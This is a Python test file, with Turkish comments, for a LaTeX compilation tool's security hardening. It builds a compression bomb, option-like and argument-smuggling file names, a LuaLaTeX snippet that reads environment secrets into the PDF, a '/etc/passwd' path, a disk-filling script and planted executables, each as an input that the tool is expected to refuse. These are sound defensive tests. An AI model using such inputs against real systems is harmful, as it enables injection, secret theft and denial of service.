    assert (dest / "sub" / "main.tex").read_bytes() == b"x"
    z2 = _zip_raw(tmp_path / "c.zip", [("sub", b"dosya"), ("sub/main.tex", b"x")])
    dest2 = tmp_path / "b"
    dest2.mkdir()
    with pytest.raises(TooliaError, match="hem dosya hem klasör"):
        latex.extract_project(z2, dest2)


def test_y2_encrypted_and_corrupt_zips_give_clear_errors(tmp_path: Path):
    # Şifreli: "şifreli" bayrağı (0x1) elle konur.
    # writestr bayrağı sıfırladığı için yerel başlıkta (+6) ve merkezi dizinde (+8) elle konur.
    enc = tmp_path / "enc.zip"
    with zipfile.ZipFile(enc, "w") as zf:
        zf.writestr("main.tex", b"x" * 20)
    raw = bytearray(enc.read_bytes())
    raw[raw.find(b"PK\x03\x04") + 6] |= 0x1
    raw[raw.find(b"PK\x01\x02") + 8] |= 0x1
    enc.write_bytes(bytes(raw))
    with pytest.raises(TooliaError, match="şifreli"):
        latex.extract_project(enc, tmp_path)
    # Bozuk CRC: içerik baytı değiştirilir.
    bad = tmp_path / "bad.zip"
    with zipfile.ZipFile(bad, "w", zipfile.ZIP_STORED) as zf:
        zf.writestr("main.tex", b"ABCDEFGH" * 10)
    raw = bytearray(bad.read_bytes())
    i = raw.find(b"ABCDEFGH")
    raw[i] ^= 0xFF
    bad.write_bytes(bytes(raw))
    out = tmp_path / "x"
    out.mkdir()
    with pytest.raises(TooliaError, match="bozuk"):
        latex.extract_project(bad, out)


def test_y2_quota_is_shared_between_zips(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setattr(latex, "MAX_ZIP_BYTES", 1500)
    z = _zip(tmp_path / "p.zip", {"main.tex": "x" * 1000})
    quota = latex.ZipQuota()
    (tmp_path / "a").mkdir()
    latex.extract_project(z, tmp_path / "a", quota=quota)
    (tmp_path / "b").mkdir()
    with pytest.raises(TooliaError, match="1 GB"):
        latex.extract_project(z, tmp_path / "b", quota=quota)


def test_y2_compression_bomb_is_rejected_before_writing(tmp_path: Path):
    bomb = tmp_path / "bomb.zip"
    with zipfile.ZipFile(bomb, "w", zipfile.ZIP_DEFLATED) as zf, \
            zf.open("main.tex", "w", force_zip64=True) as f:
        chunk = b"\0" * (1024 * 1024)
        for _ in range(120):
            f.write(chunk)
    dest = tmp_path / "proje"
    dest.mkdir()
    with pytest.raises(TooliaError, match="sıkıştırma bombası"):
        latex.extract_project(bomb, dest)
    assert not (dest / "main.tex").exists()


@needs_tex
def test_y2_job_deduplicates_files_and_rejects_dir_collision(
        settings: Settings, tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    from toolia.jobs import workers
    from toolia.jobs.models import TexToPdfRequest
    from toolia.storage import FileStore

    store = FileStore(settings.files_dir, settings.max_upload_mb)
    z = store.add_file(_zip(tmp_path / "p.zip", {"sekil/a.png": "x", "main.tex": DOC}), "p.zip")
    clash = store.add_file(_write_one(tmp_path / "sekil", "x"), "sekil")
    seen = []
    real = latex.extract_project
    monkeypatch.setattr(latex, "extract_project",
                        lambda *a, **kw: (seen.append(a[0]), real(*a, **kw))[1])
    req = TexToPdfRequest(type="tex_to_pdf", files=[z.id, z.id, z.id, clash.id])
    work = tmp_path / "is"
    work.mkdir()
    with pytest.raises(TooliaError, match="aynı adla bir klasör"):
        workers.tex_to_pdf(store, settings, req, lambda *_: None, work, "is")
    assert len(seen) == 1


def _write_one(path: Path, text: str) -> Path:
    path.write_text(text, encoding="utf-8")
    return path


@needs_tex
def test_y3_stale_pdf_is_not_returned_after_fatal_error(tmp_path: Path, tex: Path):
    """Y3: zip'le gelen ya da önceki derlemeden kalan main.pdf, ölümcül hatada başarı
    sayılıyordu. Artık hata verilir; yerinde derlemede eski PDF geri konur."""
    _write(tmp_path, {"main.tex": "\\documentclass{article}\\usepackage{boyle-bir-paket-yok}"
                                  "\\begin{document}x\\end{document}"})
    doc = pymupdf.open()
    doc.new_page()
    doc.save(tmp_path / "main.pdf")  # geçerli ama eski bir PDF
    before = (tmp_path / "main.pdf").read_bytes()
    with pytest.raises(TooliaError, match="Eksik paket"):
        latex.compile_project(tmp_path, tmp_path / "main.tex", tmp_path / "main.pdf", tex=tex)
    assert (tmp_path / "main.pdf").read_bytes() == before
    assert not (tmp_path / "main.pdf.toolia-eski").exists()


@pytest.mark.parametrize("name", ["-output-directory=x.tex", "&pdflatex.tex", "*a.tex",
                                  "yuzde%d.tex", " &pdflatex.tex", "...tex", ".gizli.tex",
                                  "  -x.tex"])
def test_y4_option_like_main_names_are_rejected(tmp_path: Path, name: str):
    # Ad, dosya okunmadan önce denetlenir (Windows `*` içeren adı zaten yazamaz).
    with pytest.raises(TooliaError, match="seçenek gibi"):
        latex.compile_project(tmp_path, tmp_path / name, tmp_path / "o.pdf",
                              tex=tmp_path / "pdflatex.exe")


def test_y4_safe_name_rejects_leading_dash_and_dot():
    for bad in ("-o.idx", "-s.ist", ".gizli.ist", "a/b.idx", "a b.idx"):
        assert not latex._SAFE_NAME.match(bad), bad
    for good in ("main.idx", "kisiler.idx", "_x-1.ist"):
        assert latex._SAFE_NAME.match(good), good


@needs_tex
@pytest.mark.skipif(GS is None, reason="Ghostscript yok")
@pytest.mark.parametrize(("folder", "name"), [("", "-h"), ("", "@liste"), ("", "yuzde%d"),
                                              ("klasor%d", "sekil")])  # D-01: yolda "%"
def test_y4_eps_names_are_not_read_as_options(tmp_path: Path, tex: Path, folder: str,
                                              name: str):
    if folder:
        tmp_path = tmp_path / folder
        tmp_path.mkdir()
    (tmp_path / f"{name}.eps").write_text(
        "%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 100 60\n"
        "/Helvetica findfont 12 scalefont setfont 20 20 moveto (EPSYAZI) show\n"
        "showpage\n%%EOF\n", encoding="ascii")
    runner = latex._Runner(tex, tmp_path, lambda *_: None)
    assert latex._convert_eps(tmp_path, GS, runner) == []
    target = tmp_path / f"{name}-eps-converted-to.pdf"
    assert latex._valid_pdf(target)
    assert sorted(p.name for p in tmp_path.glob("*.pdf")) == [target.name]


def test_o1_eps_and_cm_super_respect_the_deadline(tmp_path: Path,
                                                  monkeypatch: pytest.MonkeyPatch):
    (tmp_path / "a.eps").write_text("%!PS\n", encoding="ascii")
    runner = latex._Runner(tmp_path / "pdflatex.exe", tmp_path, lambda *_: None)
    runner.deadline = 0  # süre çoktan doldu
    called = []
    monkeypatch.setattr(latex.proc, "run", lambda *a, **k: called.append(a))
    with pytest.raises(latex.proc.TimedOut):
        latex._convert_eps(tmp_path, "gs", runner)
    assert called == []
    runner.miktex = True
    monkeypatch.setattr(latex, "_CM_SUPER_CHECKED", set())
    monkeypatch.setattr(latex, "_CM_SUPER_FAILED", {})
    with pytest.raises(latex.proc.TimedOut):
        latex._ensure_cm_super(runner)


def test_o2_failed_cm_super_install_is_retried_later_not_forever_skipped(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setattr(latex, "_CM_SUPER_CHECKED", set())
    monkeypatch.setattr(latex, "_CM_SUPER_FAILED", {})
    monkeypatch.setattr(latex, "has_cm_super", lambda *a, **k: False)
    results = iter([False, True])
    calls = []

    def install(*a, **k):
        calls.append(1)
        return next(results)

    monkeypatch.setattr(latex, "install_miktex_package", install)
    runner = latex._Runner(_fake_miktex(tmp_path), tmp_path, lambda *_: None)
    assert latex._ensure_cm_super(runner) == [latex.CM_SUPER_HINT]
    assert latex._ensure_cm_super(runner) == [latex.CM_SUPER_HINT]  # bir saat içinde denenmez
    assert len(calls) == 1
    latex._CM_SUPER_FAILED[str(runner.tex_path)] -= latex.CM_SUPER_RETRY_S + 1
    assert latex._ensure_cm_super(runner) == []
    assert latex._ensure_cm_super(runner) == []
    assert len(calls) == 2


def test_o4_uppercase_extension_and_same_stem_subfile(tmp_path: Path):
    _write(tmp_path, {"MAIN.TEX": DOC})
    assert latex.find_main(tmp_path)[0].name == "MAIN.TEX"
    other = tmp_path / "iki"
    _write(other, {"main.tex": "\\documentclass{article}\\begin{document}\\input{sub/main}"
                               "\\end{document}",
                   "sub/main.tex": "\\documentclass{article}\\begin{document}x\\end{document}",
                   "zeta.tex": DOC})
    main, _ = latex.find_main(other)
    assert main.relative_to(other).as_posix() == "main.tex"


@pytest.mark.parametrize(("source", "engine"), [
    ("\\documentclass{article}\\% \\usepackage{fontspec}", "xelatex"),
    ("\\documentclass{article}100\\\\% \\usepackage{fontspec}", "pdflatex"),
    ("\n" * 25 + "% !TEX program = xelatex\n" + DOC, "pdflatex"),
])
def test_d1_comment_and_magic_detection(source: str, engine: str):
    assert latex.pick_engine(source) == engine


def test_d1_fontspec_in_preamble_or_local_class(tmp_path: Path):
    _write(tmp_path, {"main.tex": "\\documentclass{tezsinifi}\\input{preamble}"
                                  "\\begin{document}x\\end{document}",
                      "preamble.tex": "\\usepackage{fontspec}"})
    main = tmp_path / "main.tex"
    assert latex.pick_engine(latex._read(main), latex._engine_sources(main)) == "xelatex"
    _write(tmp_path, {"preamble.tex": "", "tezsinifi.cls": "\\RequirePackage{luacode}"})
    assert latex.pick_engine(latex._read(main), latex._engine_sources(main)) == "lualatex"


def test_d2_unwrap_rejoins_79_char_lines():
    long = ("./main.tex:5: Package fontspec Error: The font \"Calibri\" cannot be found; this "
            "may be but usually is not a fontspec bug.")
    line = long[:79]
    log = line + "\n" + long[79:] + "\nl.5 x\n"
    assert "Yazı tipi bulunamadı: Calibri" in str(latex.parse_errors(latex._unwrap(log))[0])


def test_d2_babel_hint_with_class_option_and_bounded_biber_request():
    errs = [latex.TexError("Missing number, treated as zero.")]
    assert latex.babel_shorthand_hint(
        [r"\documentclass[turkish]{article}\usepackage{babel}"], errs, "")
    log = ("Package biblatex Warning: Please (re)run Biber on the file:\n(biblatex) main\n"
           "(biblatex) and rerun LaTeX afterwards.\n" + "x\n" * 3
           + "LaTeX Warning: Label(s) may have changed. Rerun to get cross-references right.\n"
           + "Please (re)run Biber on the file:\n(biblatex) main\n")
    assert latex._needs_rerun(log)
    assert latex.parse_errors("./MAIN.TEX:3: Undefined control sequence.\n")[0].line == 3


def test_o7_install_engine_worker_refuses_device(settings: Settings, tmp_path: Path):
    from toolia import access
    from toolia.jobs import workers
    from toolia.jobs.models import InstallEngineRequest

    req = InstallEngineRequest(type="install_engine", engine="miktex")
    token = access._owner.set("cihaz-1")
    try:
        with pytest.raises(TooliaError, match="yalnızca bu bilgisayardan"):
            workers.install_engine(None, settings, req, lambda *_: None, tmp_path, "is")
    finally:
        access._owner.reset(token)


@pytest.mark.parametrize(("engine", "nosocket"), [("lualatex", True), ("pdflatex", False),
                                                  ("xelatex", False)])
@pytest.mark.parametrize("miktex", [True, False])
def test_l04_lualatex_runs_without_sockets(tmp_path: Path, monkeypatch, engine, nosocket, miktex):
    """L-04: lualatex `--nosocket` olmadan çalışıyordu; eski LuaTeX'te belge ağa çıkabilir."""
    monkeypatch.setattr(latex.engines, "is_miktex", lambda _t: miktex)
    runner = latex._Runner(tmp_path / "bin" / "pdflatex.exe", tmp_path, lambda f, m: None)
    seen = []
    monkeypatch.setattr(runner, "run", lambda exe, args, label, env=None: seen.append(args)
                        or (0, ""))
    runner.tex(tmp_path / "bin" / f"{engine}.exe", tmp_path / "main.tex")
    assert ("--nosocket" in seen[0]) is nosocket
    assert "-no-shell-escape" in seen[0] and seen[0][-1] == "main.tex"


@pytest.mark.parametrize(("out", "version"), [
    ("This is LuaHBTeX, Version 1.25.7 (MiKTeX 26.5)\nDevelopment id: 7740\n", (1, 25, 7)),
    ("This is LuaTeX, Version 1.10.0 (TeX Live 2019)\n", (1, 10, 0)),
    ("This is LuaHBTeX, Version 1.22.0 (TeX Live 2025/Debian)\n", (1, 22, 0)),
    ("This is LuaTeX, Version beta-0.80.0 (TeX Live 2015)\n", None),
    ("", None),
])
def test_l04_luatex_version_is_parsed(tmp_path: Path, monkeypatch, out, version):
    monkeypatch.setattr(engines, "_run", lambda args: out)
    assert engines.luatex_version(tmp_path / "lualatex.exe") == version


class _TexStarted(Exception):
    pass


@pytest.mark.parametrize(("version", "engine", "allowed"), [
    ((1, 16, 0), "auto", False),      # CVE-2023-32700: kabuk yasağı atlatılır
    ((1, 16, 0), "lualatex", False),  # kullanıcı seçse de
    (None, "auto", False),            # sürüm okunamadı (K4)
    (None, "lualatex", False),
    ((1, 17, 0), "auto", False),      # os.remove/lfs proje dışına yazar; belge seçtiremez
    ((1, 17, 0), "lualatex", True),   # kullanıcının açık seçimi: uyarıyla
    ((1, 18, 0), "auto", True),
    ((1, 25, 7), "lualatex", True),
])
def test_l04_old_luatex_is_refused(tmp_path: Path, monkeypatch, version, engine, allowed):
    """L-04: LuaTeX sürümüne bakılmıyordu; < 1.17'de belge `-no-shell-escape`'i atlatıp komut
    çalıştırabilir, < 1.18'de `os.remove`/`lfs.chdir` proje klasörü dışında çalışır."""
    _write(tmp_path, {"main.tex": "% !TEX program = lualatex\n" + DOC})
    monkeypatch.setattr(latex._Runner, "tool", lambda self, name: tmp_path / f"{name}.exe")
    monkeypatch.setattr(engines, "luatex_version", lambda exe: version)
    started = []

    def fake_run(self, exe, args, label, env=None):
        started.append(exe)
        raise _TexStarted

    monkeypatch.setattr(latex._Runner, "run", fake_run)
    monkeypatch.setattr(latex, "_convert_eps", lambda *a: [])
    expected = _TexStarted if allowed else TooliaError
    with pytest.raises(expected) as e:
        latex.compile_project(tmp_path, tmp_path / "main.tex", tmp_path / "out.pdf",
                              tex=tmp_path / "pdflatex.exe", engine=engine)
    if allowed:
        assert started and started[0].stem == "lualatex"
    else:
        assert not started
        assert "LuaTeX" in str(e.value)


@pytest.mark.parametrize(("version", "warns"), [((1, 16, 0), True), ((1, 17, 0), True),
                                                (None, True), ((1, 18, 0), False)])
def test_l04_old_luatex_warns_in_settings(tmp_path: Path, monkeypatch, version, warns):
    pdflatex = tmp_path / "pdflatex.exe"
    for name in ("pdflatex", "xelatex", "lualatex", "kpsewhich"):
        (tmp_path / f"{name}.exe").write_bytes(b"MZ")
    monkeypatch.setattr(engines, "find_tex", lambda override="": pdflatex)
    monkeypatch.setattr(engines, "latex_engine_path", lambda tex, name: tmp_path / f"{name}.exe")
    monkeypatch.setattr(engines, "_run", lambda args: "sfrm1000.pfb" if "kpsewhich" in args[0]
                        else "")
    monkeypatch.setattr(engines, "luatex_version", lambda exe: version)
    st = engines.detect_latex(Settings())
    assert st.ok  # pdflatex ve xelatex çalışır
    assert any("LuaTeX" in w for w in st.warnings) is warns


def test_l06_biber_output_paths_are_fixed(tmp_path: Path, monkeypatch):
    """L-06: biber'in çıktı klasörü ve günlüğü de komut satırında sabit."""
    _write(tmp_path, {"main.bcf": '<bcf:controlfile xmlns:bcf="https://sourceforge.net/'
                                  'projects/biblatex"/>'})
    runner = latex._Runner(tmp_path / "bin" / "pdflatex.exe", tmp_path, lambda f, m: None)
    monkeypatch.setattr(runner, "tool", lambda name: tmp_path / "bin" / f"{name}.exe")
    seen = []
    monkeypatch.setattr(runner, "run", lambda exe, args, label, env=None: seen.append(args)
                        or (0, ""))
    latex._run_biber(runner, tmp_path / "main.tex", latex._AuxState())
    assert seen == [["--noconf", "--output-directory=.", "--output-file=main.bbl",
                     "--logfile=main.blg", "--", "main"]]


def test_l05_tex_environment_is_an_allowlist(tmp_path: Path):
    """L-05: TeX araçları kullanıcının tüm ortamını devralıyordu (sırlar, TEXMFCNF, PERL5OPT)."""
    base = {"PATH": "/usr/bin", "HOME": "/home/u", "LANG": "tr_TR.UTF-8", "LC_ALL": "C",
            "XDG_CACHE_HOME": "/c", "MIKTEX_USERCONFIG": "x", "MIKTEX_ALLOWUNSAFEOUTPUTFILES": "1",
            "AWS_SECRET_ACCESS_KEY": "s", "GITHUB_TOKEN": "t", "TEXMFCNF": ".:", "TEXINPUTS": ".:",
            "DVIPDFMXINPUTS": ".", "PERL5OPT": "-Mx", "PERL5LIB": "/x", "GS_OPTIONS": "-dNOSAFER",
            "openin_any": "a", "shell_escape": "t"}
    env = latex.tex_environment(tmp_path / "bin", base)
    assert env["PATH"] == str(tmp_path / "bin") + os.pathsep + "/usr/bin"
    for keep in ("HOME", "LANG", "LC_ALL", "XDG_CACHE_HOME", "MIKTEX_USERCONFIG"):
        assert env[keep] == base[keep]
    for gone in ("AWS_SECRET_ACCESS_KEY", "GITHUB_TOKEN", "TEXMFCNF", "TEXINPUTS", "DVIPDFMXINPUTS",
                 "PERL5OPT", "PERL5LIB", "GS_OPTIONS", "MIKTEX_ALLOWUNSAFEOUTPUTFILES"):
        assert gone not in env, gone
    assert env["openin_any"] == "p" and env["openout_any"] == "p" and env["shell_escape"] == "f"


@needs_tex
def test_l05_lualatex_cannot_read_user_secrets(tmp_path: Path, tex: Path, monkeypatch):
    """L-05: LuaLaTeX `os.getenv` ile kullanıcının ortamındaki sırrı PDF'e koyabiliyordu."""
    monkeypatch.setenv("TOOLIA_TEST_SIRRI", "gizli-anahtar-1234")
    _write(tmp_path, {"main.tex": r"\documentclass{article}\begin{document}SIR:"
                      r"\directlua{tex.print(os.getenv('TOOLIA_TEST_SIRRI') or 'YOK')}"
                      r"\end{document}"})
    latex.compile_project(tmp_path, tmp_path / "main.tex", tmp_path / "out.pdf", tex=tex,
                          engine="lualatex")
    text = pymupdf.open(tmp_path / "out.pdf")[0].get_text()
    assert "SIR:YOK" in text.replace(" ", "")
    assert "gizli-anahtar" not in text


@pytest.mark.parametrize(("log", "hint"), [
    ("! LaTeX Error: File `../ortak.tex' not found.", True),
    ("! LaTeX Error: File `/etc/passwd.tex' not found.", True),
    ("! LaTeX Error: File `C:/gizli.tex' not found.", True),
    ("! LaTeX Error: File `bolum/giris.tex' not found.", False),
])
def test_l05_outside_project_hint(log: str, hint: bool):
    assert bool(latex.outside_project_hint(log)) is hint


# --- M-02: motor çıktısı okumalarında sınır -----------------------------------------------------

def test_m02_log_and_blg_reads_are_bounded(tmp_path: Path, monkeypatch):
    r"""Belge `\loop\message` ile dev .log/.blg yazabilir; ikisi de tamamen belleğe okunuyordu.
    Hata satırları sonda olduğundan son kısım okunur."""
    monkeypatch.setattr(latex, "MAX_LOG_BYTES", 1000)
    main = tmp_path / "main.tex"
    main.with_suffix(".log").write_text("x" * 5000 + "\n! Son hata.\n", encoding="utf-8")
    log = latex._read_log(main)
    assert len(log) <= 1000 and log.endswith("! Son hata.\n")
    blg = tmp_path / "main.blg"
    blg.write_text("y" * 5000 + "\nERROR - son\n", encoding="utf-8")
    assert latex._bib_errors(blg, biber=True) == ["son"]
    monkeypatch.setattr(latex, "MAX_LOG_BYTES", 100)
    assert len(latex._read_log(main)) <= 100


def test_m02_aux_tool_jobs_are_bounded(tmp_path: Path):
    r"""`.aux`'ta yüzlerce \@newglossary (ya da günlükte yüzlerce .idx) yüzlerce makeindex
    çalıştırıyordu; aynı kayıt tekrar edince iş de tekrar ediyordu."""
    main = tmp_path / "main.tex"
    lines = []
    for i in range(60):
        lines.append(rf"\@newglossary{{g{i}}}{{l{i}}}{{o{i}}}{{i{i}}}")
        (tmp_path / f"main.i{i}").write_text("", encoding="utf-8")
    lines += [r"\@newglossary{main}{glg}{gls}{glo}"] * 50
    (tmp_path / "main.glo").write_text("", encoding="utf-8")
    main.with_suffix(".aux").write_text("\n".join(lines), encoding="utf-8")
    jobs, _notes = latex._glossary_jobs(main)
    assert len(jobs) <= latex.MAX_AUX_JOBS
    assert len({tuple(j) for j in jobs}) == len(jobs)
    log = "".join(f"Writing index file idx{i}.idx\n" for i in range(60))
    for i in range(60):
        (tmp_path / f"idx{i}.idx").write_text("", encoding="utf-8")
    assert len(latex._index_jobs(main, log)) <= latex.MAX_AUX_JOBS


def test_m02_huge_glossary_aux_is_skipped(tmp_path: Path, monkeypatch):
    monkeypatch.setattr(latex, "MAX_SCAN_BYTES", 100)
    main = tmp_path / "main.tex"
    (tmp_path / "main.glo").write_text("", encoding="utf-8")
    main.with_suffix(".aux").write_text(r"\@newglossary{main}{glg}{gls}{glo}" + "%" * 200,
                                        encoding="utf-8")
    jobs, notes = latex._glossary_jobs(main)
    assert jobs == [] and any("çok büyük" in n for n in notes)


@pytest.mark.parametrize(("tool", "mode"), [("pdflatex", "p"), ("xelatex", "p"),
                                            ("lualatex", "r"), ("makeindex", "r"),
                                            ("bibtex", "p")])
def test_texlive_openin_mode_per_tool(tmp_path: Path, monkeypatch, tool, mode):
    """TeX Live'da `openin_any=p` mutlak yolu yasaklar; pdfTeX/XeTeX TeX ağacındaki dosyalara
    "genişletilmiş denetimle" izin verir, ama LuaTeX'in `io.open`'ı (luaotfload
    ScriptExtensions.txt'i mutlak yoldan açar) ve makeindex (`-s nomencl.ist`) vermez: LuaLaTeX
    hiç başlamıyor, nomencl boş kalıyordu (CI, TeX Live 2025). Bunlara `r` (nokta dosyaları
    yine kapalı)."""
    monkeypatch.setattr(latex.engines, "is_miktex", lambda _t: False)
    runner = latex._Runner(tmp_path / "bin" / "pdflatex", tmp_path, lambda f, m: None)
    seen = {}
    monkeypatch.setattr(latex.proc, "run_lines",
                        lambda args, **kw: seen.update(kw["env"]) or (0, ""))
    runner.run(tmp_path / "bin" / tool, [], tool)
    assert seen["openin_any"] == mode
    assert seen["openout_any"] == "p"


def test_m02_compile_stops_when_folder_grows_too_much(tmp_path: Path, monkeypatch):
    """M-02: belge 15 dakika boyunca `\\loop\\write` ile diski doldurabiliyordu; derleme
    klasörünün büyümesine bakılmıyordu."""
    import sys
    import time

    monkeypatch.setattr(latex, "MAX_COMPILE_GROWTH_BYTES", 1_000_000)
    monkeypatch.setattr(latex, "DISK_CHECK_S", 0.1)
    runner = latex._Runner(tmp_path / "bin" / "pdflatex.exe", tmp_path, lambda f, m: None)
    script = ("import time; f = open('dolgu.bin', 'wb')\n"
              "for _ in range(200):\n    f.write(b'0' * 100_000); f.flush(); time.sleep(0.05)")
    started = time.monotonic()
    with pytest.raises(TooliaError, match="disk"):
        runner.run(Path(sys.executable), ["-I", "-c", script], "dolgu")
    assert time.monotonic() - started < 8
    assert (tmp_path / "dolgu.bin").stat().st_size < 10_000_000


# --- XeLaTeX'in Ghostscript çağrısı ve çalışma klasöründeki programlar ----------------------------
# Kanıt (2026-12-02, MiKTeX 26.5): zip'le gelen projeye konan `mgs.exe`, XeLaTeX derlemesinde
# çalıştı. xdvipdfmx EPS'yi "mgs.exe …" komutuyla çevirir, MiKTeX programı önce çalışma
# klasöründe arar; XeLaTeX sürücüsünü (xdvipdfmx) de adıyla çağırır. MiKTeX'in kendi mgs'si 9.25
# (2018, -dSAFER atlatma açıkları bilinen sürüm).

@pytest.mark.parametrize("name", ["mgs.exe", "xdvipdfmx.EXE", "rungs.com", "zlib1.dll",
                                  "kpathsea.bat", "x.cmd"])
def test_program_files_in_compile_folder_are_refused(tmp_path: Path, monkeypatch, name):
    _write(tmp_path, {"main.tex": DOC})
    (tmp_path / name).write_bytes(b"MZ")
    started = []
    monkeypatch.setattr(latex._Runner, "run",
                        lambda self, exe, args, label, env=None: started.append(exe) or (0, ""))
    monkeypatch.setattr(latex._Runner, "tool", lambda self, n: tmp_path / "bin" / f"{n}.exe")
    with pytest.raises(TooliaError, match="program"):
        latex.compile_project(tmp_path, tmp_path / "main.tex", tmp_path / "out.pdf",
                              tex=tmp_path / "bin" / "pdflatex.exe", engine="pdflatex")
    assert started == []


def test_xelatex_uses_our_ghostscript_by_full_path(tmp_path: Path, monkeypatch):
    """XeLaTeX PDF'i kendisi yazmaz (-no-pdf); xdvipdfmx tam yolla ve -D ile Toolia'nın sürüm
    denetimli Ghostscript'ini tam yolla gösteren şablonla çağrılır."""
    bindir = tmp_path / "bin"
    gs = tmp_path / "gs" / "gswin64c.exe"
    runner = latex._Runner(bindir / "pdflatex.exe", tmp_path, lambda f, m: None,
                           ghostscript=gs)
    monkeypatch.setattr(runner, "tool", lambda name: bindir / f"{name}.exe")
    seen = []
    monkeypatch.setattr(runner, "run", lambda exe, args, label, env=None: seen.append(
        (exe.name, args)) or (0, ""))
    (tmp_path / "main.xdv").write_bytes(b"xdv")  # XeLaTeX'in yazdığı ara çıktı
    runner.tex(bindir / "xelatex.exe", tmp_path / "main.tex")
    (tex_name, tex_args), (drv_name, drv_args) = seen
    assert tex_name == "xelatex.exe" and "-no-pdf" in tex_args
    assert drv_name == "xdvipdfmx.exe"
    template = drv_args[drv_args.index("-D") + 1]
    assert template.startswith(str(gs)) and "-dSAFER" in template
    assert drv_args[-3:] == ["-o", "main.pdf", "main.xdv"] or drv_args[-2:] == ["main.pdf",
                                                                               "main.xdv"]
    for name in ("pdflatex", "lualatex"):
        seen.clear()
        runner.tex(bindir / f"{name}.exe", tmp_path / "main.tex")
        assert len(seen) == 1 and "-no-pdf" not in seen[0][1]


def test_xelatex_without_ghostscript_never_names_a_bare_program(tmp_path: Path, monkeypatch):
    bindir = tmp_path / "bin"
    runner = latex._Runner(bindir / "pdflatex.exe", tmp_path, lambda f, m: None,
                           ghostscript=None)
    monkeypatch.setattr(runner, "tool", lambda name: bindir / f"{name}.exe")
    seen = []
    monkeypatch.setattr(runner, "run", lambda exe, args, label, env=None: seen.append(args)
                        or (0, ""))
    (tmp_path / "main.xdv").write_bytes(b"xdv")
    runner.tex(bindir / "xelatex.exe", tmp_path / "main.tex")
    template = seen[1][seen[1].index("-D") + 1]
    program = template.split(" ", 1)[0]
    assert Path(program).is_absolute() and not Path(program).exists()


@needs_tex
def test_xelatex_eps_compiles_with_our_ghostscript(tmp_path: Path, tex: Path):
    gs = engines.detect_ghostscript(Settings()).path
    if not gs or engines.latex_engine_path(tex, "xelatex") is None:
        pytest.skip("Ghostscript ya da xelatex yok")
    _write(tmp_path, {
        "sekil cizim.eps": "%!PS-Adobe-3.0 EPSF-3.0\n%%BoundingBox: 0 0 100 100\n"
                           "newpath 10 10 moveto 90 90 lineto stroke showpage\n",
        "main.tex": "\\documentclass{article}\\usepackage{graphicx}\\begin{document}"
                    "Merhaba \\includegraphics{\"sekil cizim\".eps}\\end{document}\n"})
    r = latex.compile_project(tmp_path, tmp_path / "main.tex", tmp_path / "out.pdf", tex=tex,
                              engine="xelatex", ghostscript=gs)
    with pymupdf.open(r.output) as doc:
        assert doc[0].get_drawings(), "EPS çizimi PDF'te yok"
